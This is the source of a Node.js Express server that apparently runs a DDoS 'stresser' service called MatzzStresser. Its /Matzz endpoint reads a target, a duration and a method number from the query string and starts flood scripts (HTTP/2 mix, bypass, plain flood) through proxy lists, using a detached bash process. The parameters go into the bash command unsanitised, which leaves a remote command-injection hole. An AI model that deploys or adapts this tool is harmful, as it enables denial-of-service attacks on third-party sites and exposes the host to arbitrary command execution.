const express = require('express');
const { spawn } = require('child_process');
const url = require('url');
const path = require('path');

const app = express();
const port = process.env.PORT || process.env.SERVER_PORT || 7777;

async function fetchData() {
    try {
        const response = await fetch('https://httpbin.org/get');
        const data = await response.json();
        console.log(`Website Sudah Aktif Silahkan Kunjungi -> http://${data.origin}:${port}`);
        return data;
    } catch (error) {
        console.error('Error fetching data:', error);
    }
}

function generateCommand(target, port, time, methods) {
    switch (methods) {
        case '1':
            return `node ./lib/cache/h2mix.js ${target} ${time} 100 10 proxy.txt`;
        case '2':
            return `node ./lib/cache/chap.js ${target} ${time} 100 10 proxy.txt`;
        case '3':
            return `node ./lib/cache/bypass.js ${target} ${time} 100 10 proxy.txt`;
        case '4':
            return `node ./lib/cache/flood.js ${target} ${time}`;
        default:
            return null;
    }
}

app.get('/Matzz', (req, res) => {
    // Parse URL untuk mengambil parameter query
    const queryObject = url.parse(req.url, true).query;
    const { target, port, time, methods } = queryObject;

    // Memberikan respon ke client
    res.status(200).json({
        status: 'Serangan MatzzStresser Di Mulai.... ',
        target,
        port,
        time,
        methods
    });

    // Membuat command berdasarkan parameter yang diterima
    const command = generateCommand(target, port, time, methods);

    if (command) {
        // Menggunakan spawn untuk menjalankan perintah
        const process = spawn('bash', ['-c', command], { detached: true });

        // Mendengarkan aliran stdout dan stderr
        process.stdout.on('data', (data) => {
            console.log(`Stdout: ${data}`);
        });

        process.stderr.on('data', (data) => {
            console.error(`Stderr: ${data}`);
        });

        process.on('close', (code) => {
            console.log(`Proses keluar dengan kode ${code}`);
        });
    } else {
        console.log('Metode tidak valid diberikan.');
    }
});

// Menunggu request pada port yang ditentukan
app.listen(port, () => {
    fetchData();
});

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});